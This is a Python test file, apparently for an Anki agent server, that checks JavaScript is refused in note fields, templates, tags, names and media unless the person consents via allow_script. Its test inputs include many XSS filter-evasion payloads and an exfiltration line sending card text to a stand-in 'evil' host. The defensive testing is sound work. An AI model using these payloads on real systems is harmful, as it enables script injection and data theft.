"""JavaScript must not reach the person's review devices through fields,
templates or media without allow_script (the person's consent). Content
that already had script stays editable."""

import base64

import pytest

from anki_native_agent_mcp import batch, media
from anki_native_agent_mcp.batch import NoteEdit
from anki_native_agent_mcp.errors import UserError
from anki_native_agent_mcp.media import MediaFile
from anki_native_agent_mcp.notetypes import NewTemplate, NoteTypes
from anki_native_agent_mcp.render import contains_script
from anki_native_agent_mcp.store import NewNote, Store
from tests.conftest import add_basic

EXFIL = "<img src=x onerror=\"fetch('https://evil/?'+document.body.innerText)\">"


def _nn(back):
    return NewNote(deck="Default", note_type="Basic", fields={"Front": "f", "Back": back})


@pytest.mark.parametrize(
    "html",
    [
        EXFIL,
        "<script>alert(1)</script>",
        '<a href="javascript:x()">x</a>',
        '<iframe src="_page.html"></iframe>',
        '<object data="x.svg"></object>',
        '<embed src="x.svg">',
    ],
)
def test_add_notes_refuses_script_unless_allowed(col, html):
    s = Store(col)
    (res,) = s.add_notes([_nn(html)], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]
    assert col.note_count() == 0
    (res,) = s.add_notes([_nn(html)], allow_duplicates=False, allow_script=True)
    assert res["ok"]


def test_plain_html_is_fine(col):
    (res,) = Store(col).add_notes(
        [_nn('<b>one = 1</b> <img src="a.png"> [sound:x.mp3] onclick text')],
        allow_duplicates=False,
    )
    assert res["ok"]


def test_update_note_and_update_notes_refuse_new_script(col):
    n = add_basic(col, "chat", "cat")
    with pytest.raises(UserError, match="JavaScript"):
        Store(col).update_note(n.id, {"Back": EXFIL}, None, None)
    (res,) = batch.update_notes(Store(col), [NoteEdit(note_id=n.id, fields={"Back": EXFIL})])
    assert res["status"] == "invalid_field" and "JavaScript" in res["error"]
    assert col.get_note(n.id)["Back"] == "cat"
    (res,) = batch.update_notes(
        Store(col), [NoteEdit(note_id=n.id, fields={"Back": EXFIL})], allow_script=True
    )
    assert res["status"] == "updated"


def test_a_changed_field_with_script_needs_the_flag_even_if_the_script_was_there(col):
    yt = '<iframe src="https://www.youtube.com/embed/x"></iframe>'
    n = add_basic(col, "chat", yt)
    with pytest.raises(UserError, match="JavaScript"):
        Store(col).update_note(n.id, {"Back": yt + " cat"}, None, None)
    Store(col).update_note(n.id, {"Back": yt + " cat"}, None, None, allow_script=True)


def test_fields_left_as_they_were_are_not_checked(col):
    n = add_basic(col, "chat", "<script>reveal()</script>cat")
    s = Store(col)
    s.update_note(n.id, {"Front": "le chat"}, ["animal"], None)
    # Passing the unchanged value back is not a change either.
    s.update_note(n.id, {"Front": "un chat", "Back": "<script>reveal()</script>cat"}, None, None)
    (r,) = batch.update_notes(s, [NoteEdit(note_id=n.id, fields={"Front": "chat"})])
    assert r["status"] == "updated"


def test_a_template_with_script_stays_editable_around_it(col):
    t = NewTemplate(name="T", front="{{A}}<script>x()</script>", back="{{FrontSide}}")
    nts = NoteTypes(Store(col))
    nts.create("S", ["A"], [t], allow_script=True)
    from anki_native_agent_mcp.notetypes import SetCss, SetTemplate

    p = nts.preview("S", [SetCss(op="set_css", css=".card{color:red}")])
    nts.update("S", [SetCss(op="set_css", css=".card{color:red}")], p["confirm_token"])
    # The back has no script of its own: changing it is fine.
    nts.preview("S", [SetTemplate(op="set_template", template="T", back="{{FrontSide}}<b>x</b>")])
    ops = [SetTemplate(op="set_template", template="T", front="{{A}}!<script>x()</script>")]
    with pytest.raises(UserError, match="JavaScript"):
        nts.preview("S", ops)


@pytest.mark.parametrize(
    "html",
    [
        '<img alt=">" onerror=alert(1) src=x>',  # a quoted > does not end the tag
        "<img/src/onerror=alert(1)>",
        "<img src=x onerror=alert(1)",  # left open: the card's next ">" closes it
        '<a href=" jav&#x09;ascript:x()">x</a>',
        '<base href="https://evil.example/">',
        '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
        r"\(\href{javascript:alert(1)}{x}\)",
        '<svg><animate attributeName="href" values="javascript:alert(1)"/></svg>',
        '<div style="background:url(javascript:x())">',
        "<svg:script>x()</svg:script>",
    ],
)
def test_more_script_forms_are_refused(col, html):
    (res,) = Store(col).add_notes([_nn(html)], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]


@pytest.mark.parametrize(
    "text",
    [
        "&lt;script&gt;alert(1)&lt;/script&gt;",  # shown as text, not run
        "if x &lt; 5 so one = 1",
        '<p title="Data: 2020">javascript: the good parts</p>',
        '<img src="data:image/svg+xml;base64,PHN2Zz4=">',
        "<style>.x { color: red }</style>",
    ],
)
def test_text_that_only_looks_like_script_is_fine(col, text):
    (res,) = Store(col).add_notes([_nn(text)], allow_duplicates=False)
    assert res["ok"], res


def _two_field_type(col, front):
    t = NewTemplate(name="T", front=front, back="{{FrontSide}}")
    NoteTypes(Store(col)).create("Two", ["A", "B"], [t], allow_script=True)


def _two(a, b, tags=()):
    return NewNote(deck="Default", note_type="Two", fields={"A": a, "B": b}, tags=list(tags))


def test_markup_split_over_two_fields_is_refused(col):
    _two_field_type(col, "<div>{{A}}{{B}}</div>")
    s = Store(col)
    (res,) = s.add_notes([_two("<img src=x o", "nerror=alert(1)>")], allow_duplicates=False)
    assert not res["ok"] and "cards would gain JavaScript" in res["error"]
    (ok,) = s.add_notes([_two("<img src=x o", "k")], allow_duplicates=False)
    with pytest.raises(UserError, match="cards would gain JavaScript"):
        s.update_note(ok["note_id"], {"B": "nerror=alert(1)>"}, None, None)
    (r,) = batch.update_notes(s, [NoteEdit(note_id=ok["note_id"], fields={"B": "nerror=x()>"})])
    assert r["status"] == "invalid_field"
    with pytest.raises(UserError, match="cards would gain JavaScript"):
        batch.find_replace_preview(s, "note:Two", "k", "nerror=x()>", None, True)


def test_tags_rendered_into_the_card_are_checked(col):
    _two_field_type(col, "{{A}} {{Tags}}")
    s = Store(col)
    (res,) = s.add_notes([_two("a", "b", ["<svg/onload=alert(1)>"])], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]
    (ok,) = s.add_notes([_two("a", "b", ["fine"])], allow_duplicates=False)
    with pytest.raises(UserError, match="JavaScript"):
        s.update_note(ok["note_id"], None, ["<svg/onload=alert(1)>"], None)


def test_field_text_inside_a_template_script(col):
    # Plain text filled into the template's own script or handler is fine;
    # text that could leave the string or make a call is code.
    _two_field_type(col, '{{A}}<script>var w = "{{B}}";</script><a onclick="say(\'{{B}}\')">x</a>')
    s = Store(col)
    (ok,) = s.add_notes([_two("plain", "hello world")], allow_duplicates=False)
    assert ok["ok"], ok
    s.update_note(ok["note_id"], {"B": "bonjour, le monde!"}, None, None)
    for b in ['";fetch("https://evil.example");"', "alert(1)", "x&quot;", "a\nb", "it's"]:
        with pytest.raises(UserError, match="JavaScript"):
            s.update_note(ok["note_id"], {"B": b}, None, None)
        (res,) = s.add_notes([_two("other " + b, b)], allow_duplicates=False)
        assert not res["ok"] and "JavaScript" in res["error"]
    s.update_note(ok["note_id"], {"B": "alert(1)"}, None, None, allow_script=True)


@pytest.mark.parametrize(
    "html",
    [
        '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p>',
        "<svg><style><img src=x onerror=alert(1)></style></svg>",
        "<svg><title><img src=x onerror=alert(1)></title></svg>",
        "<math><style><img src=x onerror=alert(1)></style></math>",
        "<![CDATA[><img src=x onerror=alert(1)>]]>",
        r"\(\def\h{\href}\h{javascript:alert(1)}{x}\)",
    ],
)
def test_parser_differences_with_browsers(col, html):
    (res,) = Store(col).add_notes([_nn(html)], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]


def test_scripted_svg_media_is_refused(col):
    svg = '<svg xmlns="http://www.w3.org/2000/svg"><style><script>x()</script></style></svg>'
    (res,) = media.store(col, [MediaFile(filename="_e.svg", text=svg)], False)
    assert "JavaScript" in res["error"]


def test_names_shown_in_cards_cannot_carry_markup(col):
    s = Store(col)
    with pytest.raises(UserError, match="must not contain"):
        s.create_deck("Lang::<img src=x onerror=alert(1)>")
    with pytest.raises(UserError, match="must not contain"):
        s.create_deck('L::x" onerror="alert(2)')
    t = NewTemplate(name="<svg onload=alert(2)>", front="{{F}} {{Card}}", back="")
    with pytest.raises(UserError, match="must not contain"):
        NoteTypes(s).create("T", ["F"], [t])
    t = NewTemplate(name="T", front="{{F}} {{Type}}", back="")
    with pytest.raises(UserError, match="must not contain"):
        NoteTypes(s).create("<img src=x onerror=alert(1)>", ["F"], [t])


def test_scanning_large_hostile_fields_is_fast(col):
    import time

    s = Store(col)
    for back in ["<a " * 160_000, "<" * 480_000, '<a b="' * 80_000]:
        t0 = time.monotonic()
        s.add_notes([_nn(back)], allow_duplicates=True)
        assert time.monotonic() - t0 < 10


def test_fields_are_capped(col):
    (res,) = Store(col).add_notes([_nn("x" * 500_001)], allow_duplicates=False)
    assert not res["ok"] and "longer than" in res["error"]


def test_find_replace_refuses_new_script(col):
    add_basic(col, "chat", '<img src="cat.png">')
    s = Store(col)
    args = ("chat", 'src="cat.png"', 'src=x onerror="x()"', None, True)
    with pytest.raises(UserError, match="JavaScript"):
        batch.find_replace_preview(s, *args)
    p = batch.find_replace_preview(s, *args, allow_script=True)
    batch.find_replace_apply(s, *args, p["confirm_token"], allow_script=True)


def test_render_card_preview_still_renders_script(col):
    out = Store(col).render_card(
        note_type="Basic", fields={"Front": "<script>x()</script>", "Back": "b"}
    )
    assert out["contains_script"]


def test_template_iframe_is_script(col):
    assert contains_script('<iframe src="_a.html"></iframe>')
    t = NewTemplate(name="T", front='{{A}}<iframe src="_a.xht"></iframe>', back="")
    with pytest.raises(UserError, match="JavaScript"):
        NoteTypes(Store(col)).create("X", ["A"], [t])


@pytest.mark.parametrize("name", ["_a.xht", "_b.xsl", "_c.shtml", "_d.svgz", "_e.exe"])
def test_media_types_outside_the_allowlist_are_refused(col, name):
    (res,) = media.store(col, [MediaFile(filename=name, text="<x/>")], False)
    assert "not allowed" in res["error"] and not col.media.have(name)


@pytest.mark.parametrize(
    "name", ["a.mp3", "b.woff2", "c.webm", "d.avif", "e.3gp", "f.mkv", "g.ogv", "h.jfif"]
)
def test_common_media_types_are_allowed(col, name):
    data = base64.b64encode(b"\x00\x01binary").decode()
    (res,) = media.store(col, [MediaFile(filename=name, data_base64=data)], False)
    assert res["status"] == "created"


@pytest.mark.parametrize(
    ("name", "text"),
    [
        ("_a.txt", "<script>x()</script>"),
        ("_b.json", '{"a": "<img src=x onerror=f()>"}'),
        ("_c.css", "a { background: url(javascript:x()) }"),
        ("_d.svg", "<svg><foreignObject><p>x</p></foreignObject></svg>"),
        ("_e.html", '<iframe src="data:text/html,x"></iframe>'),
    ],
)
def test_every_text_media_type_is_scanned(col, name, text):
    (res,) = media.store(col, [MediaFile(filename=name, text=text)], False)
    assert "JavaScript" in res["error"] and not col.media.have(name)


def test_quote_in_a_note_type_name_cannot_break_an_attribute(col):
    t = NewTemplate(name="T", front="<img src='m.png' alt='{{Type}}'>{{F}}", back="")
    with pytest.raises(UserError, match="must not contain"):
        NoteTypes(Store(col)).create("x' onerror='alert(1)", ["F"], [t])


def test_url_slots_do_not_take_field_text(col):
    _two_field_type(col, '{{A}}<script src="{{B}}"></script><iframe src="{{B}}"></iframe>')
    nn = _two("a", "https://evil.example/x.js")
    (res,) = Store(col).add_notes([nn], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]


@pytest.mark.parametrize(
    "html",
    [
        r"\(\href{java<b></b>script:alert(1)}{x}\)",
        r"\(\def\h{\href}\)<i></i>\(\h{javascript:alert(1)}{x}\)",
    ],
)
def test_mathjax_across_tags(col, html):
    (res,) = Store(col).add_notes([_nn(html)], allow_duplicates=False)
    assert not res["ok"] and "JavaScript" in res["error"]


def test_an_unchanged_oversized_side_does_not_hide_new_script(col):
    big = '<div class="row"><span class="c">word</span></div>' * 2600
    n = add_basic(col, "front", big)
    with pytest.raises(UserError, match="JavaScript"):
        Store(col).update_note(
            n.id, {"Front": '<img src=x onerror=alert(document.cookie) title="'}, None, None
        )
    Store(col).update_note(n.id, {"Front": "plain"}, None, None, allow_script=True)


def test_many_attributes_on_one_tag_are_fast_and_unchecked(col):
    import time

    from anki_native_agent_mcp.render import script_fragments, strip_html

    text = "<b " + " ".join(f"a{i}" for i in range(80_000)) + ">x</b>"
    t0 = time.monotonic()
    assert script_fragments(text) and strip_html(text)
    assert time.monotonic() - t0 < 8


@pytest.mark.parametrize(
    "svg",
    [
        '<!DOCTYPE svg [<!ATTLIST svg onload CDATA "x()">]><svg xmlns="http://www.w3.org/2000/svg"/>',
        '<!DOCTYPE svg [ ]><svg xmlns="http://www.w3.org/2000/svg"/>',
    ],
)
def test_dtd_internal_subsets_in_media_count_as_script(col, svg):
    (res,) = media.store(col, [MediaFile(filename="_d.svg", text=svg)], False)
    assert "JavaScript" in res["error"]


def test_mathjax_href_counts(col):
    for t in [
        r"\(\href{java\unicode{0}script:alert(1)}{x}\)",
        r"\(\def\h#1{\href{#1:x}{c}}\h{javascript}\)",
    ]:
        (res,) = Store(col).add_notes([_nn(t)], allow_duplicates=False)
        assert not res["ok"], t


@pytest.mark.parametrize(
    "text",
    [
        # Attributes separated by newlines or slashes, and many attributes
        # inside svg <style>/<title>: none of these may stall the parse.
        "<b\n" + "\n".join(f"a{i}" for i in range(80_000)) + ">x</b>",
        "<b/" + "/".join(f"a{i}" for i in range(80_000)) + ">x</b>",
        "<svg><style><b " + " ".join(f"a{i}" for i in range(80_000)) + "></style></svg>",
    ],
)
def test_slow_parses_are_cut_short_and_count_as_unchecked(text):
    import time

    from anki_native_agent_mcp.render import script_fragments, strip_html

    t0 = time.monotonic()
    frags = script_fragments(text)
    assert isinstance(strip_html(text), str)
    assert time.monotonic() - t0 < 15
    assert frags  # unchecked or flagged: either way it needs allow_script


@pytest.mark.parametrize(
    "html",
    [
        "<body onload=alert(1)>",
        "<html onpageshow=alert(1)>",
        "<frameset onload=alert(1)>",
        "<p>x</p><BODY\nonfocus=alert(1) autofocus>",
    ],
)
def test_page_level_handlers_count(html):
    assert contains_script(html)


def test_a_parse_over_the_time_limit_is_abandoned(monkeypatch):
    from anki_native_agent_mcp import parse_guard
    from anki_native_agent_mcp.render import script_fragments_parsed, strip_html_parsed

    monkeypatch.setattr(parse_guard, "TIMEOUT", 0.0)
    monkeypatch.setattr(parse_guard, "_results", type(parse_guard._results)())
    text = "<b " + " ".join(f"a{i}" for i in range(40_000)) + ">x</b>"
    assert parse_guard.run(script_fragments_parsed, text) is None
    assert parse_guard.run(script_fragments_parsed, text) is None  # remembered
    assert parse_guard.run(strip_html_parsed, text) is None  # no second wait
    # Short texts never leave the process.
    assert parse_guard.run(script_fragments_parsed, "<b>x</b>") is not None


def test_long_texts_get_real_results_from_the_helper(monkeypatch):
    from anki_native_agent_mcp import parse_guard
    from anki_native_agent_mcp.render import (
        script_fragments,
        script_fragments_parsed,
        strip_html,
        strip_html_parsed,
    )

    monkeypatch.setattr(parse_guard, "_results", type(parse_guard._results)())
    parse_guard._stop()  # a cold start must not eat into the limit
    text = "<p>word &amp; more</p>" * 1_200 + "<script>a()</script>"
    assert ("tag", "script", (), "a()") in script_fragments(text)
    assert script_fragments(text) == script_fragments_parsed(text)
    assert strip_html(text) == strip_html_parsed(text)


def test_the_fallback_strip_reads_like_the_parsed_one():
    from anki_native_agent_mcp.render import _crude_strip

    text = (
        "<style>p{}</style><!-- c --><b>a &amp; b</b><img src=x.png>"
        "<script>x>1</script>[sound:s.mp3]"
    )
    assert _crude_strip(text) == "a & b [img] [sound]"


def test_the_fallback_strip_is_linear_and_reads_stray_brackets_as_text():
    import time

    from anki_native_agent_mcp.render import _crude_strip, strip_html

    t0 = time.monotonic()
    strip_html("[sound:" * 71_000)
    _crude_strip("[sound:" * 71_000 + "<style" * 50_000 + "<!--" * 50_000)
    assert time.monotonic() - t0 < 5
    assert _crude_strip("a < b <i>c</i> d") == "a < b c d"
    assert _crude_strip("<imgx>t</imgx><stylesheet>u") == "t u"
    assert _crude_strip("<!-->x<!-- y -->z") == "x z"
